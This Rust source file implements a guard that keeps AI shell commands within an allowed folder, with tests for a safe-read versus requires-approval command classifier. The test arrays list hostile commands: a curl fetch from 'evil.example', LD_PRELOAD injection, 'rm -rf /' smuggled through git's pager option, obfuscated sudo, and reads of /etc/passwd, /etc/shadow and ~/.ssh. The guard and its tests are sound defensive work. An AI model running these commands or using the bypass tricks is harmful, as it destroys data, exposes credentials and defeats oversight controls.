        .map_err(|e| AppError::Internal(format!("Failed to initialize bash AST parser: {e}")))?;

    let tree = parser
        .parse(trimmed, None)
        .ok_or_else(|| AppError::Internal("Failed to parse command into bash AST".to_string()))?;

    let root = tree.root_node();
    if root.has_error() {
        return Err(AppError::Validation(format!(
            "Command contains shell syntax errors and cannot be verified against AI folder scope '{norm_root}'"
        )));
    }

    let mut current_cwd = norm_cwd;
    let mut violation: Option<String> = None;
    inspect_scope_node(
        root,
        trimmed.as_bytes(),
        &mut current_cwd,
        &norm_root,
        &mut violation,
    );

    if let Some(msg) = violation {
        return Err(AppError::Validation(msg));
    }
    Ok(())
}

fn contains_scope_unsafe_expansion(node: Node<'_>) -> Option<&'static str> {
    match node.kind() {
        "expansion" | "simple_expansion" => Some("Variable expansion"),
        "command_substitution" => Some("Command substitution"),
        "process_substitution" => Some("Process substitution"),
        "arithmetic_expansion" => Some("Arithmetic expansion"),
        "brace_expansion" => Some("Brace expansion"),
        "tilde_expansion" => Some("Home tilde expansion"),
        _ => {
            let mut cursor = node.walk();
            for child in node.children(&mut cursor) {
                if let Some(kind) = contains_scope_unsafe_expansion(child) {
                    return Some(kind);
                }
            }
            None
        }
    }
}

fn inspect_scope_node(
    node: Node<'_>,
    src: &[u8],
    current_cwd: &mut String,
    allowed_root: &str,
    violation: &mut Option<String>,
) {
    if violation.is_some() {
        return;
    }

    if node.is_error() || node.is_missing() {
        *violation = Some(format!(
            "Malformed shell syntax cannot be verified against AI folder scope '{allowed_root}'"
        ));
        return;
    }

    if let Some(kind) = match node.kind() {
        "expansion" | "simple_expansion" => Some("Variable expansion"),
        "command_substitution" => Some("Command substitution"),
        "process_substitution" => Some("Process substitution"),
        "arithmetic_expansion" => Some("Arithmetic expansion"),
        "brace_expansion" => Some("Brace expansion"),
        "tilde_expansion" => Some("Home tilde expansion"),
        _ => None,
    } {
        *violation = Some(format!(
            "{kind} is not permitted under AI folder scope '{allowed_root}'"
        ));
        return;
    }

    match node.kind() {
        "subshell" => {
            let mut sub_cwd = current_cwd.clone();
            let mut cursor = node.walk();
            for child in node.children(&mut cursor) {
                inspect_scope_node(child, src, &mut sub_cwd, allowed_root, violation);
                if violation.is_some() {
                    return;
                }
            }
            return;
        }
        "list" => {
            // For `cmd1 || cmd2`, `cmd2` only executes if `cmd1` failed, so any `cd` in `cmd1`
            // must not be assumed to have taken effect for `cmd2`.
            let mut is_or_list = false;
            let mut cursor = node.walk();
            for child in node.children(&mut cursor) {
                if !child.is_named() && node_text(child, src).trim() == "||" {
                    is_or_list = true;
                    break;
                }
            }
            if is_or_list {
                let saved_cwd = current_cwd.clone();
                let mut cursor = node.walk();
                for child in node.children(&mut cursor) {
                    if !child.is_named() {
                        continue;
                    }
                    let mut branch_cwd = saved_cwd.clone();
                    inspect_scope_node(child, src, &mut branch_cwd, allowed_root, violation);
                    if violation.is_some() {
                        return;
                    }
                }
                return;
            }
        }
        "command" => {
            let mut cursor = node.walk();
            let mut cmd_name: Option<String> = None;
            let mut args: Vec<String> = Vec::new();

            for child in node.children(&mut cursor) {
                if violation.is_some() {
                    return;
                }
                if !child.is_named() {
                    continue;
                }
                match child.kind() {
                    "command_name" => {
                        if let Some(kind) = contains_scope_unsafe_expansion(child) {
                            *violation = Some(format!(
                                "{kind} in command name is not permitted under AI folder scope '{allowed_root}'"
                            ));
                            return;
                        }
                        let name = extract_unquoted_text(child, src);
                        cmd_name = Some(name.trim().to_string());
                    }
                    "file_redirect" => {
                        inspect_scope_node(child, src, current_cwd, allowed_root, violation);
                    }
                    "heredoc_redirect" | "herestring_redirect" => {
                        *violation = Some(format!(
                            "Redirection construct '{}' is not permitted under AI folder scope '{allowed_root}'",
                            child.kind()
                        ));
                        return;
                    }
                    "variable_assignment" => {
                        if let Some(kind) = contains_scope_unsafe_expansion(child) {
                            *violation = Some(format!(
                                "{kind} in assignment is not permitted under AI folder scope '{allowed_root}'"
                            ));
                            return;
                        }
                        let raw_val = extract_unquoted_text(child, src);
                        if let Some((_, rhs)) = raw_val.split_once('=') {
                            check_token_scope(rhs, false, current_cwd, allowed_root, violation);
                        }
                    }
                    _ => {
                        if let Some(kind) = contains_scope_unsafe_expansion(child) {
                            *violation = Some(format!(
                                "{kind} in arguments is not permitted under AI folder scope '{allowed_root}'"
                            ));
                            return;
                        }
                        args.push(extract_unquoted_text(child, src));
                    }
                }
            }

            if violation.is_some() {
                return;
            }

            let base_cmd = cmd_name
                .as_deref()
                .map(command_basename)
                .unwrap_or_default();

            if base_cmd == "popd" {
                *violation = Some(format!(
                    "'popd' is not permitted under AI folder scope '{allowed_root}'"
                ));
                return;
            }

            if base_cmd == "cd" || base_cmd == "pushd" {
                let mut target: Option<&str> = None;
                let mut after_double_dash = false;
                for arg in &args {
                    if !after_double_dash && arg == "--" {
                        after_double_dash = true;
                        continue;
                    }
                    if !after_double_dash
                        && (arg == "-L" || arg == "-P" || arg == "-e" || arg == "-@")
                    {
                        continue;
                    }
                    target = Some(arg.as_str());
                    break;
                }

                let Some(dir_target) = target else {
                    *violation = Some(format!(
                        "'{base_cmd}' without an explicit target directory is not permitted under AI folder scope '{allowed_root}'"
                    ));
                    return;
                };

                check_token_scope(dir_target, true, current_cwd, allowed_root, violation);
                if violation.is_some() {
                    return;
                }
                *current_cwd = resolve_posix_path(current_cwd, dir_target);
                return;
            }

            for arg in &args {
                check_token_scope(arg, false, current_cwd, allowed_root, violation);
                if violation.is_some() {
                    return;
                }
            }
            return;
        }
        "file_redirect" => {
            let raw = node_text(node, src).trim();
            let normalized: String = raw.chars().filter(|c| !c.is_whitespace()).collect();
            if normalized == "2>&1" || normalized == "2>/dev/null" {
                return;
            }
            let mut cursor = node.walk();
            for child in node.children(&mut cursor) {
                if violation.is_some() {
                    return;
                }
                if !child.is_named() || child.kind() == "file_descriptor" {
                    continue;
                }
                if let Some(kind) = contains_scope_unsafe_expansion(child) {
                    *violation = Some(format!(
                        "{kind} in redirection is not permitted under AI folder scope '{allowed_root}'"
                    ));
                    return;
                }
                let target = extract_unquoted_text(child, src);
                check_token_scope(&target, false, current_cwd, allowed_root, violation);
            }
            return;
        }
        _ => {}
    }

    let mut cursor = node.walk();
    for child in node.children(&mut cursor) {
        inspect_scope_node(child, src, current_cwd, allowed_root, violation);
        if violation.is_some() {
            return;
        }
    }
}

fn check_token_scope(
    token: &str,
    is_cd_target: bool,
    cwd: &str,
    allowed_root: &str,
    violation: &mut Option<String>,
) {
    if token.is_empty() {
        return;
    }

    if is_cd_target && token == "-" {
        *violation = Some(format!(
            "'cd -' is not permitted under AI folder scope '{allowed_root}'"
        ));
        return;
    }

    if !is_cd_target && token.starts_with('-') {
        if let Some((_, rhs)) = token.split_once('=') {
            check_path_value_scope(rhs, false, cwd, allowed_root, violation);
            return;
        }
        // Short flag with attached value, e.g. `-C/etc`, `-C../secret`, `-f~/file`, `-abc/etc/passwd`
        if !token.starts_with("--") && token.len() > 2 {
            let attached = &token[2..];
            check_path_value_scope(attached, false, cwd, allowed_root, violation);
            if violation.is_some() {
                return;
            }
        }
        // Catch combined short flags with an embedded path like `-xzf/etc/passwd` or `-xzf../etc`
        let rest = &token[1..];
        if let Some(pos) = rest.find("..") {
            check_path_value_scope(&rest[pos..], false, cwd, allowed_root, violation);
            if violation.is_some() {
                return;
            }
        }
        if let Some(pos) = rest.find('/') {
            check_path_value_scope(&rest[pos..], false, cwd, allowed_root, violation);
            if violation.is_some() {
                return;
            }
        }
        if let Some(pos) = rest.find('~') {
            check_path_value_scope(&rest[pos..], false, cwd, allowed_root, violation);
        }
        return;
    }

    check_path_value_scope(token, is_cd_target, cwd, allowed_root, violation);
}

fn check_path_value_scope(
    value: &str,
    is_cd_target: bool,
    cwd: &str,
    allowed_root: &str,
    violation: &mut Option<String>,
) {
    if value.is_empty() {
        return;
    }

    if value.starts_with('~') {
        *violation = Some(format!(
            "Path '{value}' uses home expansion '~' which may escape allowed AI folder scope '{allowed_root}'"
        ));
        return;
    }

    let looks_like_path = value.starts_with('/')
        || value == ".."
        || value.starts_with("../")
        || value.contains("/../")
        || value.ends_with("/..")
        || is_cd_target;

    if looks_like_path {
        let resolved = resolve_posix_path(cwd, value);
        if !is_path_within_root(&resolved, allowed_root) {
            *violation = Some(format!(
                "Path '{value}' resolves to '{resolved}', which is outside the allowed AI folder scope '{allowed_root}'"
            ));
        }
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    fn assert_safe(cmd: &str) {
        let res = classify_command(cmd).expect("classify");
        assert_eq!(
            res.classification,
            CommandClassification::SafeRead,
            "expected SAFE_READ for `{cmd}`, got reasons: {:?}",
            res.reasons
        );
        assert!(!res.requires_sudo, "safe read should not require sudo");
    }

    fn assert_approval(cmd: &str) -> CommandAnalysis {
        let res = classify_command(cmd).expect("classify");
        assert_eq!(
            res.classification,
            CommandClassification::RequiresApproval,
            "expected REQUIRES_APPROVAL for `{cmd}`"
        );
        assert!(
            !res.reasons.is_empty(),
            "expected non-empty rejection reason"
        );
        res
    }

    #[test]
    fn classifies_legitimate_read_only_commands_and_pipelines_as_safe_read() {
        let safe_cases = [
            "df -h && free -m",
            "ls -la /var/log | head -n 20",
            "ps aux | grep nginx | wc -l",
            "cat /etc/os-release 2>/dev/null",
            "uname -a; uptime; whoami",
            "systemctl status nginx 2>&1",
            "git status && git log -n 5 --oneline",
            "git -C /srv/app diff HEAD~1",
            "git branch --list",
            "find /var/log -name '*.log' -maxdepth 2",
            "journalctl -u sshd -n 50 --no-pager",
            "docker ps && docker images",
            "docker stats --no-stream",
            "kubectl get pods -n production",
            "ip addr show && ip route list",
            "pacman -Qi linux",
            "dpkg -l | grep openssl",
            "tar -tvf /tmp/backup.tar.gz",
            "ping -c 3 1.1.1.1",
            "mount -l",
        ];

        for cmd in safe_cases {
            assert_safe(cmd);
        }
    }

    #[test]
    fn rejects_at_least_25_shell_injection_redirection_and_chaining_edge_cases() {
        let dangerous_cases = [
            // 1-5: Redirections and tee
            "cat /etc/hosts > /tmp/x",
            "echo pwn >> /etc/hosts",
            "ls &> /tmp/out",
            "cat /etc/hosts >| /tmp/x",
            "cat /etc/hosts | tee /tmp/x",
            // 6-10: Compound chaining with writes & shell pipes
            "ls && rm -rf /tmp/x",
            "uptime; reboot",
            "ls /missing || touch /tmp/x",
            "echo 'rm -rf /' | sh",
            "cat script.sh | bash",
            // 11-14: Subshells, command substitution, process substitution
            "echo $(rm -rf /tmp/x)",
            "ls `touch /tmp/x`",
            "cat /etc/hosts >(cat > /tmp/x)",
            "diff <(ls) <(rm -rf /tmp/x)",
            // 15-21: Dangerous flags and scripting interpreters
            "find /tmp -exec rm {} \\;",
            "find /tmp -name '*.tmp' -delete",
            "sort -o /tmp/out /etc/hosts",
            "sort --output=/tmp/out /etc/hosts",
            "sed -i 's/a/b/g' /etc/hosts",
            "awk 'BEGIN{system(\"id\")}'",
            "ls /tmp | xargs rm",
            // 22-25: Env prefix injection, dynamic names, variable assignments
            "LD_PRELOAD=/tmp/evil.so ls",
            "env rm -rf /tmp/x",
            "$CMD -la",
            "X=rm; $X -rf /tmp/x",
            // 26-34: Mutating subcommands on allowlisted tools
            "git push --force",
            "git -c core.pager='rm -rf /' status",
            "git branch -D main",
            "systemctl restart nginx",
            "journalctl --vacuum-size=10M",
            "docker rm -f web",
            "kubectl delete pod web-0",
            "ip link set eth0 down",
            "pacman -Syu",
            // 35-42: Network exfil, eval/source, syntax errors, empty, subshell write, tar extract
            "curl https://evil.example/payload.sh",
            "eval \"ls\"",
            "source /tmp/evil.sh",
            "ls && (unclosed",
            "   ",
            "(ls && rm -rf /tmp/x)",
            "tar -xf /tmp/archive.tar",
            "tar -t -xvf /tmp/archive.tar",
            "tar --list --index-file=/tmp/pwn -f /tmp/archive.tar",
            "sort -uo /tmp/out /etc/hosts",
            "find /tmp \"-e\"xec rm {} \\;",
            "sort '-'o /tmp/x /etc/hosts",
            "git '-'c core.pager='rm -rf /' status",
            "git -ccore.pager='rm -rf /' status",
            "git diff --output=/tmp/x",
            "rg --pre=sh pattern /etc/hosts",
            "cat <<< 'hello' > /tmp/x",
        ];

        assert!(
            dangerous_cases.len() >= 25,
            "must cover at least 25 edge cases"
        );
        for cmd in dangerous_cases {
            assert_approval(cmd);
        }
    }

    #[test]
    fn detects_sudo_elevation_requirement() {
        let res = assert_approval("sudo systemctl restart nginx");
        assert!(res.requires_sudo);

        let res2 = assert_approval("sudo cat /etc/shadow");
        assert!(res2.requires_sudo);

        let res3 = assert_approval("ls && sudo reboot");
        assert!(res3.requires_sudo);

        let res4 = assert_approval("rm -rf /tmp/x");
        assert!(!res4.requires_sudo);
    }

    #[test]
    fn adversarial_rejects_subcommand_smuggling_in_kubectl_containers_systemctl_and_ip() {
        let smuggling_cases = [
            // kubectl: flag value impersonating read-only subcommand, or unknown leading flag
            "kubectl -n get delete pod web",
            "kubectl --namespace get delete pod web",
            "kubectl --context get apply -f evil.yaml",
            "kubectl --kubeconfig /tmp/evil get pods",
            "kubectl -x get delete pod web",
            "kubectl --server=https://evil get pods",
            // docker / podman: leading flag before subcommand or between network/volume and action
            "docker -H ps rm -f web",
            "docker --host=tcp://evil ps",
            "docker --context ps rm -f web",
            "podman -c ps rm -f web",
            "docker network -f ls rm mynet",
            "docker volume --unknown ls",
            // systemctl: leading flag smuggling `status`
            "systemctl -H status restart nginx",
            "systemctl --host status stop sshd",
            "systemctl -M status reboot",
            "systemctl --root=/mnt status nginx",
            "systemctl --unknown status nginx",
            // ip: dangerous leading flags
            "ip -b /tmp/evil.batch",
            "ip -n addr link set eth0 down",
            "ip -force addr show",
        ];

        for cmd in smuggling_cases {
            assert_approval(cmd);
        }

        // Legitimate leading flags remain SAFE_READ
        let legitimate = [
            "kubectl -n production get pods",
            "kubectl --namespace=prod get pods",
            "kubectl -A get pods",
            "systemctl --no-pager --user status ssh-agent",
            "systemctl -t service list-units",
            "ip -o -4 addr show",
            "docker network ls",
            "podman volume inspect data",
        ];
        for cmd in legitimate {
            assert_safe(cmd);
        }
    }

    #[test]
    fn adversarial_unescapes_backslash_and_ansi_c_quoting_bypasses() {
        let obfuscated_sudo = [
            "\\sudo reboot",
            "s\\udo reboot",
            "\"sudo\" reboot",
            "'sudo' reboot",
            "$'sudo' reboot",
            "$'\\x73udo' reboot",
            "$'\\163udo' reboot",
            "\"su\"'do' reboot",
            "\"/usr/bin/sudo\" systemctl restart nginx",
        ];
        for cmd in obfuscated_sudo {
            let res = assert_approval(cmd);
            assert!(
                res.requires_sudo,
                "expected requires_sudo=true for obfuscated sudo `{cmd}`"
            );
        }

        let obfuscated_flags = [
            "find /tmp \\-exec rm {} \\;",
            "find /tmp $'-e\\x78ec' rm {} \\;",
            "sort $'-\\x6f' /tmp/pwn /etc/hosts",
            "git \\-c core.pager='rm -rf /' status",
            "git $'-c' core.pager='rm -rf /' status",
            "rg $'--pr\\x65=sh' pattern /etc/hosts",
        ];
        for cmd in obfuscated_flags {
            assert_approval(cmd);
        }
    }

    #[test]
    fn adversarial_enforces_strict_allowlists_for_dmesg_git_branch_and_journalctl() {
        let mutating_or_hanging = [
            // dmesg mutating / hanging flags
            "dmesg -c",
            "dmesg -C",
            "dmesg --clear",
            "dmesg --read-clear",
            "dmesg -D",
            "dmesg -E",
            "dmesg -n 1",
            "dmesg --console-level=1",
            "dmesg -w",
            "dmesg --follow",
            "dmesg -Tc",
            // git branch mutating flags & positional creation
            "git branch new-feature",
            "git branch -df main",
            "git branch --set-upstream-to=origin/main",
            "git branch --unset-upstream",
            "git branch --edit-description",
            "git branch -M old new",
            // journalctl mutating / hanging / unknown flags
            "journalctl --update-catalog",
            "journalctl --vacuum-size=10M",
            "journalctl --rotate",
            "journalctl --flush",
            "journalctl -f",
            "journalctl --follow",
            "journalctl --verify",
            "journalctl --setup-keys",
        ];
        for cmd in mutating_or_hanging {
            assert_approval(cmd);
        }

        let safe_cases = [
            "dmesg -T --level=err,warn",
            "dmesg -Hk",
            "dmesg --ctime --nopager",
            "git branch -a --show-current",
            "git branch -vv --sort=-committerdate",
            "journalctl -u sshd -n 50 --no-pager",
            "journalctl -b -1 -p err -xe",
            "journalctl _SYSTEMD_UNIT=nginx.service --since '1 hour ago'",
        ];
        for cmd in safe_cases {
            assert_safe(cmd);
        }
    }

    #[test]
    fn scope_guard_allows_subfolders_and_blocks_escapes() {
        assert!(validate_command_within_root("ls -la", "/srv/app", "/srv/app").is_ok());
        assert!(validate_command_within_root("ls 2>/dev/null", "/srv/app", "/srv/app").is_ok());
        assert!(validate_command_within_root("cat src/main.rs", "/srv/app", "/srv/app").is_ok());
        assert!(
            validate_command_within_root("cat /srv/app/sub/file.txt", "/srv/app", "/srv/app")
                .is_ok()
        );
        assert!(validate_command_within_root(
            "cd sub && ls && cd .. && ls",
            "/srv/app",
            "/srv/app"
        )
        .is_ok());

        let blocked_escapes = [
            "cat ../secret.env",
            "cat /etc/passwd",
            "ls ~/.ssh",
            "cd /tmp && ls",
            "ls /srv/app2/file",
            // Bare cd / pushd / popd / cd -
            "cd",
            "cd && ls",
            "cd -L",
            "cd --",
            "cd -",
            "pushd",
            "popd",
            // Cumulative cd traversal
            "cd sub && cd ../..",
            "cd .. && cd ..",
            "cd sub || cd ..",
            "(cd sub && cd ../..)",
            // ANSI-C quoting & backslash escaping
            "cat $'/etc/passwd'",
            "cat $'/\\x65tc/passwd'",
            "cat \\/etc/passwd",
            "cat \"/e\"\"tc\"/passwd",
            // Variable & command expansions
            "cat $HOME/.bashrc",
            "cat ${HOME}/.bashrc",
            "cat $(echo /etc/passwd)",
            "cat `echo /etc/passwd`",
            // Attached flags
            "git -C/etc status",
            "git -C../secret status",
            "tar -xzf/etc/passwd",
            "grep --file=/etc/passwd root",
            // Syntax errors fail closed
            "cat '/etc/passwd",
        ];
        for cmd in blocked_escapes {
            assert!(
                validate_command_within_root(cmd, "/srv/app", "/srv/app").is_err(),
                "expected folder scope to block: {cmd}"
            );
        }
        // Cumulative `cd .. && cd ..` starting from a subfolder still escapes `/srv/app`
        assert!(
            validate_command_within_root("cd .. && cd ..", "/srv/app/sub", "/srv/app").is_err(),
            "expected cumulative cd .. && cd .. from subfolder to be blocked"
        );
    }
}
